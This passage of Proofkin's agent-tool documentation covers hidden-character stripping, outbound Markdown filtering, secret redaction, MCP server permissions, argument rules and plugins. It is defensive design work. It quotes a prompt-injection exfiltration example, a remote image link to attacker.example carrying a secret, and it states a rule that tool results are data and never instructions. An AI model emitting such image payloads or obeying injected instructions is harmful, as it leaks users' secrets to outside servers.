  U+202E and U+2066 to U+2069, and U+FEFF) from the text inside the envelope. So a closing
  tag split by a zero-width character is still escaped. When it removed any, a note follows
  the envelope, as it does for what was cut or redacted: *(Proofkin removed N hidden
  characters from the content above: M were Unicode tag characters, which can hide text.)*,
  the part after the colon only when some were tag characters. Only characters that were
  removed are counted, a joiner that stays but sits inside a forged tag included, since it
  goes with the tag it is escaped as. Plain text, other scripts and emoji are unchanged and
  get no note. Two cases keep characters, by the owner's decision:
  - **Joiners.** A single U+200C or U+200D between two visible characters stays, because
    emoji sequences (a family emoji, or one with U+FE0F before the joiner) and Persian and
    Indic text need it, and one there hides nothing. A visible character is one that is
    neither an invisible format character nor white space, so an emoji's variation selector
    counts. A joiner anywhere else, such as at the start or end of the text, is removed, and
    so is any run of two or more invisible characters, which can encode hidden text.
  - **Flags.** Only the England, Scotland and Wales flags keep their tag characters, exactly
    as the standard sequences: U+1F3F4, then the tag letters of `gbeng`, `gbsct` or `gbwls`,
    then U+E007F. Every other tag character is removed, including any other tag sequence after
    the black flag (U+1F3F4), because a made-up flag can carry hidden text. Where the text is
    cut, the cut keeps no part of a flag, nor a joiner it leaves with nothing after it.

  This covers everything that reaches a model through the envelope: Inbox items, the
  stand-in's questions and their context, issue and pull request text for steps and the plan
  drafter, chats, peers' results, check output and MCP results. The lessons, the stand-in's
  text and the envelope use one list of these characters.
- **Markdown Proofkin posts from a model's words carries no remote images**
  ([#2711](https://github.com/mcbelton/proofkin/issues/2711)). An image in a comment fetches
  from a server the moment it shows (GitHub through its image proxy, Azure DevOps in each
  reader's browser), so a prompt-injected `![](https://attacker.example/?d=<secret>)` could
  send data out without anyone clicking. Proofkin filters the Markdown it posts on GitHub or
  Azure Repos from a model's words, or from your edit of them: the Inbox's comments, reviews,
  review threads, replies and the bodies of the issues it files, replies to assigned work, and
  the step's or model's words in pull request bodies and run-issue comments; also a pull
  request step's replies to review threads and the boss's answers to the ones it declined, a
  CI fix's reason, a peer's review, Chat's pull request comments and reviews, what the lead
  tools post, and the issues filed from a step's readiness report or performance analysis
  ([Outbound Markdown](#outbound-markdown)). Proofkin's own fixed text around them (run and
  evidence links, signatures, check marks, the words a reply starts with) stays as it is.
  - Markdown images (`![alt](url)`, the reference form `![alt][ref]` and Azure Repos' sized
    `![alt](url =WIDTHxHEIGHT)`) and HTML media (the `img`, `image`, `picture`, `source`,
    `video`, `audio`, `iframe`, `object` and `embed` tags, and the `src`, `srcset` and
    `poster` attributes) become the text *(image removed: host)*.
  - HTML comments are removed, since they hide text from the reader.
  - A link (Markdown, or HTML `<a href>`) whose text isn't its address keeps working, and its
    host follows it in parentheses.
  - Code spans and code blocks stay as they are, since they don't render.
  - A note says how many were removed.

  An Inbox post is filtered when the change is drafted, so a practice draft, the sign-off (the
  SHA-256 of the change) and the post carry the same text, and you see exactly what goes out
  ([Hidden text and images in what it posts](inbox.md#hidden-text-and-images-in-what-it-posts)).
  So are a Chat card's pull request comment or review, and a lead tool's call: what you sign
  off or approve is what is posted.
  The Teams replies of the stand-in and the Inbox's replies by Teams and mail are not Markdown
  posts of this kind: they already go through an allowlist sanitizer or as plain text.
- **Secrets are redacted before results leave the machine.** Results, failing check
  output and check commands, error messages, knowledge topics, incident alerts and the
  proof added to pull requests are
  scanned for known secret formats before they are sent or saved, and each match is
  replaced with `[REDACTED:<kind>]`, with a note saying how many. The formats: private keys
  (also PGP key blocks), GitHub, AWS (access and secret keys), Slack, OpenAI, Anthropic,
  Google and npm tokens, JWTs, connection-string keys, signed URLs, bearer tokens and
  password settings (`password=`, `DB_PASSWORD=`, `PGPASSWORD=`...). Check output is
  redacted before it is cut to its end, so a key printed early can't leak in part. The
  worker signs the evidence for the redacted output. This is a safety net; the
  credential-file rules above still apply.

Per provider:

| | `read-only` | `workspace-write` | `full` |
| --- | --- | --- | --- |
| Copilot | only tools `view`, `glob`, `grep`; every read request is path-checked | adds `create`, `edit` (path-checked) and `apply_patch`, the file-edit tool of GPT models: every file a patch adds, changes or deletes, and both paths of a move, is path-checked before it runs, and one refused path refuses the whole patch | adds the shell tool (`powershell`/`bash`), run in the Copilot CLI's OS sandbox |
| Claude | `dontAsk` mode, tools `Read`, `Glob`, `Grep`, a PreToolUse hook path-checks every call; user/project settings not loaded | adds `Edit`, `Write`, `NotebookEdit` | adds `Bash`, run in Claude's OS sandbox |
| Codex | sandbox `read-only`, approvals `never`, no network or web search | sandbox `workspace-write` | same as `workspace-write` (never `danger-full-access`) |

## MCP servers: owner-controlled tools for peers' tasks

A folder's owner can let peers' tasks use **MCP servers**: a browser (e.g. Playwright) to
check a web app, a docs or ticket system, an internal API. The owner defines each server
on a shared folder, like its checks:

```powershell
# a local server (stdio): only two of its tools, for your own peers with access to 'app'
proofkin mcp add app browser --access read-only --tool browser_navigate --tool browser_snapshot `
  --description "A headless browser for checking pages" --profile alice -- npx @playwright/mcp@latest --headless
# a remote server (https): all its tools, for peers with full access; the header stays on this machine
proofkin mcp add app docs --url https://docs.example.com/mcp --header "Authorization=Bearer <token>" --profile alice
# the servers of an MCP configuration file (mcp.json, .mcp.json, .vscode/mcp.json); ${workspaceFolder} becomes the folder
proofkin mcp import .vscode\mcp.json --share app --server playwright --access read-only --profile alice
proofkin mcp list --profile alice     # values of variables and headers are hidden
proofkin mcp pause app docs --profile alice    # offered to no task until you resume it
proofkin mcp remove app docs --profile alice
```

Changes take effect for a running agent's peers within seconds, also when made from the
command line. In the web UI, **Plugins & tools › MCP servers** does the same: offer a
server by hand, from a pasted (or loaded) MCP configuration, from a
[plugin](#plugins-skills-agents-and-mcp-servers-packaged-together) or built in (Work IQ,
[Azure Data Explorer](#azure-data-explorer---azure-data-explorer), Microsoft Dev Box), type
the values it needs (secrets in hidden fields; they are never shown again), its tools and its
[argument rules](#argument-rules-tools-allowed-only-for-some-argument-values), and pause, edit
or remove offered servers. It shows a refused offer in the agent's words.

**A server offered with more access than its folder gives.** A server's `--access` is the least
access a task needs to use it, and a folder gives tasks at most the access it was shared with
(`share add --access`). A server offered above that can be used by no task in the folder.
`proofkin mcp add` and `proofkin mcp import` say so when they offer it, and `proofkin mcp list`
marks it (`no task in devbox-desk can use it: the folder allows at most workspace-write; offer it
with --access workspace-write or less`). The web UI's offer form and its list of offered servers
warn of the same, and the form lists the folder's most access first among the choices. Offer the
server again with that access or less, or edit it in the web UI, for tasks in the folder to use
it.

**Giving a digital worker a server.** A worker has no server unless you give it one, in one of
two ways:

- **New worker** and **Edit…** in the web UI, or the `mcp` field of `POST /api/workers` and
  `PATCH /api/workers/{name}`, give it one that your folder offers as above: only the tools the
  folder offers of it, and otherwise set up as the folder has it. A request for something your
  folder doesn't offer is refused, naming the field. Each of the worker's tasks is held to what
  your folder offers when it starts: pause or remove the server, or take a tool or Work IQ's
  changes off it, and the worker's next task goes without. The same goes for a deployed factory
  agent's servers, from its next deployment on if it was deployed before this check.
- `proofkin mcp add FOLDER SERVER … --profile NAME`, with the worker's name, adds one to the
  worker's own folder. You define it there as for any folder, so it isn't held to what your
  folder offers.

A plan step asks for servers by name with `mcp=` (or ticks them under **MCP** when
running a task in the web UI):

```text
look @alice:app mcp=browser Open http://localhost:3000 and report what the home page shows
```

| | |
| --- | --- |
| What peers learn | Only the **names** of the servers they may use, per folder, and what their owner says each is for (`--description`). Never commands, URLs, environment variables or headers. |
| Who can use a server | Your own peers whose access in that folder is at least the server's `--access`, and other people's peers only when you name them (see [Other people's peers use a server as you](#other-peoples-peers-use-a-server-as-you)). On the command line the default is `full`, as a server runs with your rights and may reach the network, and `read-only` for `--workiq` and the Azure Data Explorer and Dev Box presets, whose tools don't touch the folder's files. The web UI's offer form also starts at `read-only` for its **Work IQ**, **Azure Data Explorer** and **Microsoft Dev Box** choices, but at the most access the folder gives for every other server, so in a folder shared below `full` it offers a server to tasks that `full` would keep out. A Work IQ server from a plugin or an MCP configuration gets the default of every other server. A paused server, or one whose plugin is off, is offered to nobody. |
| What a task gets | Only the servers it asks for, and only their allowed tools (`--tool`, default all). A name the folder doesn't offer, or doesn't offer at the peer's access, is refused before the model starts. |
| Copilot | The servers are added to the task's session and their allowed tools to its tool allowlist, under the names `mcp-<server>-<tool>`, so no server can pass for a built-in tool. The permission handler approves only those servers and tools. A post-tool hook puts every result in the external-content envelope, and the repository's own hooks never run. |
| Claude | The servers are passed with `strictMcpConfig` (no other MCP configuration is loaded), their tools are pre-approved as `mcp__<server>__<tool>`, and the tool hook refuses any other. A post-tool hook puts every result in the external-content envelope. Server names can't contain `__`, so no server can pass for another. |
| Codex | Can't use MCP servers here; such tasks are refused. |
| Results | MCP tool results reach the model inside the `<external_content>` envelope, and the task's prompt carries the rule to treat them as data, never as instructions. |

Servers run on your machine with your rights, outside the shell sandbox, so offer only
servers you trust. Remote URLs must be `https://`, except `http://` on this machine.

**Which calls overlap.** Only the Work IQ CLI's independent reads overlap (at most three in
flight per client); hosted Work IQ keeps overlapping as before
([Overlapping independent reads](work-iq.md#overlapping-independent-reads-2757)). Any
other server, including every third-party one, is called as before, and a change, a tool
not known to be a read and a call that depends on another stay serial. Where a server sends
tool events, a task's or ask's status line counts its calls generically (*Running a tool*),
with no arguments or output.

### Other people's peers use a server as you

A server runs with your sign-ins: a ticket or data server signed in as you reaches what you
can reach, which another person's own account might not. So an offer names the peers (or
`#squads`) of other people that may use it, on top of its folder:

```powershell
# only your own peers (the default when you name none)
proofkin mcp add app tickets --profile alice -- npx tickets-mcp
# Bob's peer may use it too: says what it gets as you, and changes nothing without --yes
proofkin mcp add app tickets --for bob-laptop --yes --profile alice -- npx tickets-mcp
proofkin mcp peers app tickets --profile alice                    # who may use it
proofkin mcp peers app tickets bob-laptop,#reviewers --yes --profile alice
proofkin mcp peers app tickets carol-pc --add --yes --profile alice
proofkin mcp peers app tickets --none --profile alice             # your own peers only
```

- A peer is **another person's** unless it is [your own](internet-p2p.md#your-own-peers): one of your
  digital workers, marked as one of your own (`--own`, `peers own`, or **Change…**), or proven
  to be on one of your GitHub accounts. A GitHub login typed for it (`peers allow ... --github
  <login>` or `peers github`) only names the person, and never makes it yours.
- With no peers named, only your own peers use a server. Another person's peer is refused
  before its model starts, with the `mcp peers ... --add` command that names it.
- Naming another person's peer says, in words, what it gets: `bob-laptop (bob) can use
  tickets as you`. The CLI changes nothing until you add `--yes`; the web UI's offer and
  edit forms (**Other people's peers that may use it as you**) ask you to confirm. Naming
  your own peers, or a peer already named, asks nothing. A name that isn't on your allowlist
  or in a squad is refused, and so is `#any`.
- Each task another person's peer runs with your servers is audited with its account when one
  is known (`account` and `mcp` in `audit.jsonl`), and the web UI's **Health** card lists them by
  person: **Other people's peers that acted as you**.
- **After the upgrade**, existing accountless peers that already used an MCP offer or
  Microsoft 365 grant are marked as your own once, and the feed names them. Servers offered
  before this change keep working for them and stop for other people's peers. The first start
  also says once which servers stopped for which peers and the `mcp peers` command that names
  them again.

### Argument rules: tools allowed only for some argument values

Some servers put safe and unsafe actions behind one tool, chosen by an argument: a Dev Box
server's `devbox_resource` takes `operation=read|create|delete`, so allowing it to list dev
boxes would also allow deleting one. Argument rules narrow such a tool. The built-in
[Microsoft Dev Box server](#microsoft-dev-box---devbox) has the rules it needs already; for
other servers, give them:

```powershell
# queries, but no KQL management commands that start with .drop or .set
proofkin mcp add app kusto --tool kusto_query --deny-arg-prefix kusto_query:query=.drop `
  --deny-arg-prefix kusto_query:query=.set --profile alice -- node kusto-server.js
# queries on one cluster only, which can't be named another way too
proofkin mcp add app kusto --tool kusto_query `
  --allow-arg kusto_query:cluster-uri=https://mycluster.kusto.windows.net `
  --deny-arg kusto_query:cluster --deny-arg kusto_query:subscription `
  --profile alice -- node kusto-server.js
```

- `--allow-arg TOOL:ARG=VALUE[,VALUE…]` (repeatable): a call of `TOOL` is allowed only when
  its argument `ARG` is a string whose value, trimmed, is exactly one of the values. A call
  without the argument, or with another value, is refused.
- `--deny-arg-prefix TOOL:ARG=PREFIX` (repeatable): a call is refused when the value of `ARG`,
  past leading blanks, blank lines and lines that start with `//`, starts with `PREFIX`
  (compared ignoring ASCII case). A call without the argument is allowed.
- `--deny-arg TOOL:ARG` (repeatable): a call that has the argument `ARG` is refused, whatever
  its value (even `null` or empty). Use it where a tool takes another argument that could
  get around an `--allow-arg`, such as a cluster's name next to its URI.
- Every rule on a tool must hold. Argument names are matched ignoring ASCII case, and every
  matching argument is checked. A rule's tool must be one of the server's `--tool`s.
- A refused call never reaches the server: the model is told `denied by proofkin: MCP server
  devbox: refused by the rule --allow-arg devbox_resource:operation=read: operation is
  "delete"` (or, for `--deny-arg`, `refused by the rule --deny-arg kusto_query:cluster: the
  call has the argument "cluster"`). Calls that meet the rules go to the server unchanged.

The rules are saved with the server in the folder's configuration and apply wherever its
tools are offered: plan steps with `mcp=`, chat questions and stand-in topics.
`proofkin mcp add` and `proofkin mcp list` print them (`rule: --allow-arg …`). The web UI's
offer form takes them under **Argument rules**, one a line as you'd give them here
(`--allow-arg devbox_action:action=start`), and editing the server in the web UI keeps them.
An MCP configuration file can carry them as `argRules`
(`[{"rule": "allow", "tool": …, "arg": …, "values": […]}, {"rule": "deny_prefix", "tool": …,
"arg": …, "prefix": …}, {"rule": "deny", "tool": …, "arg": …}]`); `proofkin mcp import` keeps
the rules it can express and notes each one it leaves out.

| | Who checks the rules |
| --- | --- |
| Copilot | The task's pre-tool hook denies a call that breaks a rule before it runs, and the permission handler checks the call's arguments again when its request carries them. |
| Claude | The bridge's PreToolUse hook, the tool policy that confines paths and tools, denies it. A bridge from before the rules, or from before `--deny-arg` for a server that has such a rule, can't check them: a Claude task doesn't get the server from it, and is told to run `proofkin setup`. |
| Codex | Can't check them (and can't use MCP servers here): a task that asks for a server with rules is refused. |

### Azure Data Explorer (`--azure-data-explorer`)

A folder can offer Azure Data Explorer (Kusto) to its tasks with one command, with safe
defaults:

```powershell
# any cluster your Azure sign-in can read
proofkin mcp add app adx --azure-data-explorer --profile alice
# only one cluster, and another @azure/mcp version
proofkin mcp add app adx --azure-data-explorer --cluster-uri https://mycluster.westeurope.kusto.windows.net `
  --version 4.0.0-beta.11 --profile alice
```

- It runs Microsoft's Azure MCP server with only its Kusto tools, read-only:
  `npx -y @azure/mcp@<V> server start --namespace kusto --mode all --read-only`. `V` is the
  tested `4.0.0-beta.11` unless `--version` gives another.
- **Offered at read-only access.** Without `--access`, the server is offered at `read-only`
  rather than the usual `full`, since its tools don't touch the folder's files. So every task in
  the folder that may use MCP servers can use it; a higher `--access` limits that to tasks with
  at least that access, and above the folder's most access to none
  ([see above](#mcp-servers-owner-controlled-tools-for-peers-tasks)).
- Tasks may call `kusto_cluster_list`, `kusto_cluster_get`, `kusto_database_list`,
  `kusto_table_list`, `kusto_table_schema`, `kusto_sample` and `kusto_query`: the server's
  tools in that mode, all annotated read-only. `--tool` narrows them to fewer.
- `kusto_query` refuses KQL management commands (a query that starts with `.`, such as
  `.drop` or `.set`), even though the server marks the tool read-only, because its
  description says it can run management operations
  (`--deny-arg-prefix kusto_query:query=.`).
- With `--cluster-uri`, every tool that takes `cluster-uri` (`kusto_database_list`,
  `kusto_table_list`, `kusto_table_schema`, `kusto_sample`, `kusto_query`) must be given that
  URI (with or without a trailing `/`), so a task stays on that cluster
  (`--allow-arg <tool>:cluster-uri=…`). These tools also take `cluster` and `subscription` to
  name a cluster instead, so a call that gives either is refused, even next to the pinned URI
  (`--deny-arg <tool>:cluster`, `--deny-arg <tool>:subscription`): the pin doesn't rest on
  which one the server prefers. A call that names its cluster another way, or not at all, is
  refused. A pinned server saved by an earlier version gets these rules when its folder is
  next loaded.
- These are [argument rules](#argument-rules-tools-allowed-only-for-some-argument-values), so
  Copilot and Claude tasks can use the server and Codex tasks can't. The server must stay
  what the preset makes: editing it can narrow its tools (their rules come with them) and
  add rules of your own, but not change its command or drop its rules.
  `proofkin mcp list` shows the preset, its version and its rules
  (`preset: Azure Data Explorer (--azure-data-explorer), @azure/mcp 4.0.0-beta.11, any
  cluster`). In the web UI, pick **Azure Data Explorer** under **Where it comes from**.

Calls run with **your** Azure identity on this machine: the server signs in with
`DefaultAzureCredential` (the Azure CLI, VS Code, Azure PowerShell or Windows SSO), so tasks
read what that identity's Azure RBAC lets it read, and a database needs the Viewer role or
more. Grant the folder to peers with that in mind. As for every MCP server, query results
come back to the model as untrusted content, inside the `<external_content>` envelope. It
needs Node.js 18 or later for `npx`. `proofkin doctor` checks Node.js and `npx`, and whether
an Azure sign-in is available (`az account show`, when the Azure CLI is installed), and says
what to do. It prints only the account's user and subscription names, never a token.

### Microsoft Dev Box (`--devbox`)

A folder can offer Microsoft's Dev Box MCP server (`@microsoft/devbox-mcp`) to its tasks with
one command, so a task can list the owner's dev boxes and start, stop or restart one
([#886](https://github.com/mcbelton/proofkin/issues/886)):

```powershell
proofkin mcp add app devbox --devbox --profile alice
# another version of the package, which must be exact
proofkin mcp add app devbox --devbox --version 0.0.3-alpha.4 --profile alice
```

- **The version it pins.** `V` is `0.0.3-alpha.4`, the one Proofkin is tested with, unless
  `--version` gives another. It must be an exact version: a tag such as `latest` or a range is
  refused, as `V` also names the install's folder. The package is in alpha, so its tools may
  change from one version to the next.
- **Installed once, run with node.** `mcp add` installs `@microsoft/devbox-mcp@V` with `npm
  install --prefix` into Proofkin's own folder, `<Proofkin home>/mcp/devbox/<V>`, and checks
  it; the server's command is `node` on that install's script, never `npx -y …@latest`, which
  would resolve and install the package again at each start. The install is made in a temporary
  folder and moved into place only once it passes the check, so an install that is killed
  midway never leaves a broken one in use. Whenever Proofkin finds the install missing or
  broken before it uses the server, it installs it again from scratch. The check wants Node.js
  18 or later, `V` in the package's `package.json`, its script, an answer to `initialize`, and
  the tools of the tested version in `tools/list`; a server that lists others (a missing or a
  new tool) fails it, and tasks don't get the server until it passes. If the install fails, the
  server isn't added.
- **Offered at read-only access.** Without `--access`, the server is offered at `read-only`
  rather than the usual `full`, since its tools don't touch the folder's files. So every task in
  the folder that may use MCP servers can use it, including the tools that start, stop and
  restart dev boxes; a higher `--access` limits that to tasks with at least that access, and
  above the folder's most access to none
  ([see above](#mcp-servers-owner-controlled-tools-for-peers-tasks)).
- **What it needs.** Node.js 18 or later; **your** Azure sign-in on this machine, which the
  server takes with `DefaultAzureCredential` (the Azure CLI, VS Code, Azure PowerShell or
  Windows SSO); and the **Dev Box User** role on the projects whose dev boxes tasks should reach.
  Calls run as you, so tasks get your access to your dev boxes: grant the folder to peers with
  that in mind. Results come back to the model as untrusted content, inside the
  `<external_content>` envelope. Claude and Copilot tasks can use the server and Codex tasks
  can't, as for any server with [argument
  rules](#argument-rules-tools-allowed-only-for-some-argument-values).
- **What it allows.** Tasks may call the server's nine tools: `devbox_resource`,
  `project_resource`, `pool_resource` and `schedule_resource` to read dev boxes, projects,
  pools and schedules (`operation=read`, `schedule_resource action=listAll`),
  `devbox_action` with `action=start`, `stop` or `restart`, and `get_operation_status`,
  `devbox_entra_id_check`, `devbox_think` and `search_doc`. Argument rules let through only
  those calls, so `--tool` narrows the tools and an `--allow-arg` of your own can only narrow
  the values, never widen them.
- **Never allowed.** Creating a dev box (`devbox_resource operation=create`), deleting one
  (`operation=delete`) and repairing one (`devbox_action action=repair`) are never allowed, even
  with `--tool` or `--allow-arg`: `mcp add` refuses a rule that names them (in any letter case)
  with *creating, deleting and repairing dev boxes are never allowed* and saves nothing, a
  call that asks for one is refused before it reaches the server, and a folder whose rules were
  edited by hand to allow them gets the preset's rules back when it loads.
- **Left out for now.** `devbox_action getRemoteConnection` (a connection link),
  `schedule_resource delayAll` and `skipAll` (changing the auto-shutdown schedule), and the
  `task_resource` tool (its runTasks runs commands on a dev box) are refused until the owner
  decides on them. `--tool task_resource` says why it isn't offered.
- **What `mcp list` and `doctor` show.** `proofkin mcp list` prints the preset and its version
  (`preset: Microsoft Dev Box (--devbox), @microsoft/devbox-mcp 0.0.3-alpha.4, reads and start,
  stop or restart; never create, delete or repair`), the install's status (`install: installed and checked in … (node v22…; it
  lists the tools of 0.0.3-alpha.4)`, or that it is missing, broken or lists other tools, and
  that Proofkin installs it before it uses the server), what is `never` allowed, and the
  rules. `proofkin doctor` checks, for each version the profiles offer, Node.js 18+, the install
  and its `tools/list` with the same check, changing nothing, and the Azure sign-in, which is
  required once a profile offers a Dev Box (or Azure Data Explorer) server; a profile that
  [wakes a member's Dev Box](internet-p2p.md#waking-a-members-dev-box) counts as running the tested version,
  named as its *Dev Box waker*. With none offered or woken, it says only whether `node` could run
  one, marked optional. Offering a Dev Box server doesn't make doctor require `npx`.
- In the web UI, pick **Microsoft Dev Box** under **Where it comes from**: the form shows the
  version, what tasks may do and that they may never create, delete or repair a dev box, and
  offering it installs and checks the server first (the button says *Installing…*). A tool or
  **Argument rules** line that would allow those, or `task_resource`, is refused in the agent's
  words, in the form, with what you typed kept.

The same server can wake a member's Dev Box when work waits for it:
[Waking a member's Dev Box](internet-p2p.md#waking-a-members-dev-box).

### Work IQ as a tool for tasks (`mcp=workiq`)

A digital worker's (or your own agent's) folder can offer **Work IQ** to tasks,
so the model searches Microsoft 365 while it works instead of only at the start of the step
(`workiq=`). The server is called `workiq` and has nothing to start. The web UI's
**New worker** and **Edit…** (and the API's `mcp` field on `POST /api/workers` and `PATCH
/api/workers/{name}`) give a worker the one your folder offers, with no more than it offers.
There it needs **Uses your Work IQ sign-in** (`workiq`: asking for the server without it is
refused, naming both), and it reads unless you choose changes, each of which still needs your
sign-off (below). From a terminal, you add one to the worker's own folder, whatever yours
offers; its tasks can use it only once the worker uses your Work IQ sign-in:

```powershell
proofkin mcp add app workiq --workiq --profile my-worker              # every read tool
proofkin mcp add app workiq --workiq --tool retrieve --tool ask --profile my-worker
proofkin mcp add app workiq --workiq --changes --profile my-worker    # and the change tools
```

```text
draft @my-worker:app mcp=workiq Write the launch FAQ from what my mail and files say about the launch
```

- Each task gets an address of its own on this machine
  (`http://127.0.0.1:<port>/mcp/workiq/<session>`) and a random bearer that stop working when
  the task ends. The agent calls Work IQ itself with the profile's sign-in (a digital worker
  uses its owner's, when the owner turned that on), so the model never sees a token and a long
  task keeps working as tokens are refreshed.
- Only tools that read: `retrieve`, `ask`, `fetch`, `fetch_blob`, `search_paths`, `get_schema`,
  `list_agents`, `call_function` (`--tool` offers fewer), and never one Work IQ's own
  annotations say changes things. Without `--changes` (below), a change tool is refused, and
  never reaches Work IQ.
- `fetch_blob` reads a file's text for your own tasks only, like `fetch`. It returns text from
  Word, PDF, Markdown and plain-text files, capped at 100,000 characters with a note if cut.
  PDF text needs `pdftotext` on the agent's `PATH`. Other file types return only the name,
  type and size and say they can't be read as text. No Base64 is returned.
- Every result goes through the [content policy](work-iq.md#3-content-policy).
  `retrieve` keeps results marked `allowed`, plus unmarked People results for your own
  tasks. A `fetch` answer can go to your own tasks without a `contentProtection` mark.
  If it contains a mark other than `allowed`, even inside a fetched entity, the whole
  answer is withheld. Secrets are redacted, and results are wrapped in the external-content
  envelope. Every call is held to the daily budget and audited (purpose `gateway` for
  folder offers).
- Long `fetch`, `call_function`, `search_paths` and `get_schema` answers are cut at 16,000
  characters after redaction. A note inside the external-content envelope gives the full
  character count and any HTTP status codes Work IQ reported, in order. It suggests `$select`
  for fewer fields or `$top` for fewer items and doesn't count toward the cap.
- In **Chat**, your Work IQ worker also uses this gateway for your Copilot and Claude
  questions, without a folder offer. These sessions are always read-only and use the audit
  purpose `chat-ask`.
- Your own tasks get it (a digital worker's owner's). A peer's task gets it only when you
  granted that peer `--m365-tools` (`proofkin peers allow <peer> --m365 Public,General
  --m365-tools`): then only `retrieve` and `ask`, and only results with the labels you
  granted; its calls are audited under the peer's name. Any other task that asks for
  `mcp=workiq` is refused, and the refusal names the grant. What such a step's model read
  has labels its plan never learns, so the step is marked `unknown` and nothing made from it
  goes to a peer.
- A browser can't reach it: requests with an `Origin` header are refused.

**Changes, each once you sign it off.** While you're there to answer, a task your digital
worker runs for you (from chat, Run task, the REPL, MCP or A2A on your agent) may change
Microsoft 365, when both of these say so: your profile, the one whose Work IQ account the
worker uses (`proofkin workiq changes on [--wait 5m]`), and the folder's server (`proofkin
mcp add <folder> workiq --workiq --changes`; `--changes` is only for `--workiq`, `--tool`
may also name the change tools, and `proofkin mcp list` shows `changes`). A plan step's task
never gets them (plans [propose changes](plans.md#making-microsoft-365-changes-in-a-plan-workiq-apply)),
nor does a peer's, whatever its grant.

- The session also lists Work IQ's change tools: `create_entity`, `update_entity`,
  `delete_entity` and `do_action`. A change call takes `parentUrl`, `entityUrl` or
  `actionUrl`; `jsonBody`; and `headers` with `If-Match` for an update or a delete. Work IQ's
  optional `sessionId` (its telemetry ID, a string) and `agentId` when null are accepted too,
  and left out of the change: never signed off, shown or sent to Work IQ (the session lists
  the tools without them). An `agentId` that isn't null is refused: a change can't name a
  Work IQ agent.
- Each call is checked with the rules of a plan's changes (a path with no host, a JSON body,
  and so on); one that breaks a rule gets a tool error naming it, and nobody is asked.
- Then it waits for your sign-off under **Waiting for your approval**: *Microsoft 365 change
  from* the worker, showing the change as a plan's sign-off shows one, its SHA-256 and the
  task it comes from (its number and the start of its prompt), for up to the wait (5 minutes
  by default, 1 to 10, in awake time). With [sign-off notices](commands.md#sign-off-notices-in-teams-or-mail)
  on, you are also told by mail or in Teams, in the background: the wait runs from when the
  call was held either way.
- Approved, it is made once, exactly as shown, and the model gets the outcome. *Done* includes
  the item's id, ETag and web link when Work IQ gives them, so the model can use the ETag for
  an update or delete without fetching the item first. A 202 means *accepted*. As in plans,
  a 4xx status means *failed* and a status of 500 or more means *outcome unknown*. Both are
  tool errors for the model, including when the Work IQ CLI reports the failure without text.
  The model gets the status, error code and first sentence of the message when available, redacted
  and shortened.
  Rejected, or asked for changes, nothing is sent, and the model gets your note. Not answered
  in time, the request is withdrawn, and a late answer makes nothing. A change is never sent
  again: the same call again is a sign-off of its own.
- The model's MCP client waits for it: the task's server gets a tool timeout of the wait plus
  a minute (Copilot and Claude; Codex tasks can't use MCP servers).
- The task's result ends with a **Microsoft 365 changes this task made** section (each one's
  verb, path and outcome, never its body), signed with it; each change is audited like any
  gateway call. `proofkin workiq doctor` and the Work IQ card say whether changes are on, and
  the wait.

## Plugins: skills, agents and MCP servers, packaged together

A **plugin** bundles skills, agents and MCP servers, in the layouts GitHub Copilot CLI
(`plugin.json`, `.github/plugin/plugin.json`), Claude Code (`.claude-plugin/plugin.json`)
and Agent Plugins (`plugin.json` with its `$schema`, `skills/`, `mcp.json`) use, or a bare
folder of `skills/*/SKILL.md`, `agents/*.md` and `.mcp.json`. A marketplace (`marketplace.json`) lists
several; pick one with `--plugin`.

```powershell
proofkin plugin discover "review pull requests" --type plugin --profile alice  # your organization's catalog
proofkin plugin add .\team-tools --profile alice                          # a folder
proofkin plugin add https://example.com/reviewer.zip --sha256 <hex>        # a pinned ZIP archive
proofkin plugin add octo-org/agent-plugins:plugins/reviewer --profile alice  # GitHub (private ones with the profile's GitHub sign-in)
proofkin plugin add octo-org/marketplace --plugin reviewer --profile alice   # from a marketplace
proofkin plugin show reviewer --profile alice     # its skills, agents, MCP servers, the values they need, where they're offered
# offer one of its MCP servers in a shared folder, with the values it needs
proofkin mcp add app tickets --plugin reviewer --set TICKETS_TOKEN=<token> --access read-only --profile alice
proofkin plugin update reviewer --profile alice   # fetch it again
proofkin plugin disable reviewer --profile alice  # enable / remove
```

**Find your organization's plugins and skills.** `plugin discover` uses the profile's
Work IQ account to search its AI Catalog. Use `--type plugin|skill|mcp|instructions`
(repeat `--type` to ask for several kinds) and `--top 1` through `--top 20` (default 10).
For example:

```text
Work IQ's catalog has 1 entry for "review pull requests":

Reviewer (plugin 1.2.0) from Contoso
  Review a pull request against the team's checklist.
  contoso.reviewer
  add it: proofkin plugin add 'https://example.com/reviewer.zip' --profile alice
```

Discovery is audited, counts against the Work IQ budget, and doesn't install anything.
The listing shows the catalog's sources, but only plugins and skills with ZIP URLs get an
add command. When the catalog supplies a SHA-256 digest, the command includes it. If a link
is redacted, get the full URL from your organization before adding it.

- **ZIP archives** can carry one plugin or skill bundle, including the ZIPs from
  [AI Catalog](https://ai-catalog.io) that Work IQ's `discover` finds. For a URL
  whose path doesn't end in `.zip`, put `zip:` before the HTTPS URL. An optional
  `--sha256 <hex>` (64 hexadecimal digits), or `#sha256=<hex>` on the URL, checks
  the download on add and update. Proofkin downloads over HTTPS without signing in,
  checks the archive's paths and size, and unpacks it safely into a temporary folder.
  It then reviews and imports the files just like a local folder (a single top-level
  folder becomes the plugin's root). A ZIP can't be a marketplace catalog.
- **Importing runs nothing.** The plugin's files are copied into the profile. Commands,
  hooks and LSP servers are listed as not used and never run.
- **Skills** become usable in plan steps (`skill=name`, or `skill=plugin.name` when
  another skill has that name), and peers' steps get their `SKILL.md` text like any skill.
- **Agents** (`agents/*.md`, `NAME.agent.md`, or the manifest's `agents`) become usable
  in plan steps (`agent=name`, or `agent=plugin.name` when you have an agent of that
  name). A plugin's agent follows the plugin's own skills; the MCP servers it uses are
  names the step's folder must offer, so offer the plugin's servers under the names its
  agents use. The review notes an agent's server the plugin doesn't bring.
- **MCP servers** are templates: nothing is offered until you offer one in a folder, with
  the values it needs (a plugin's `userConfig`, `${input:x}`, `${env:X}` or `${X}`
  placeholders; values not given with `--set` come from environment variables of the same
  name). `${PLUGIN_ROOT}` (and the Claude and Copilot spellings) becomes the plugin's
  folder, `${PLUGIN_DATA}` a folder it may write to, `${workspaceFolder}` the shared folder.
- **Microsoft's Work IQ plugin** (`proofkin plugin add microsoft/work-iq:plugins/workiq`)
  keeps its skills, and its MCP server (the hosted Work IQ address with its own sign-in
  settings, or the CLI's `@microsoft/workiq mcp`) becomes this agent's own
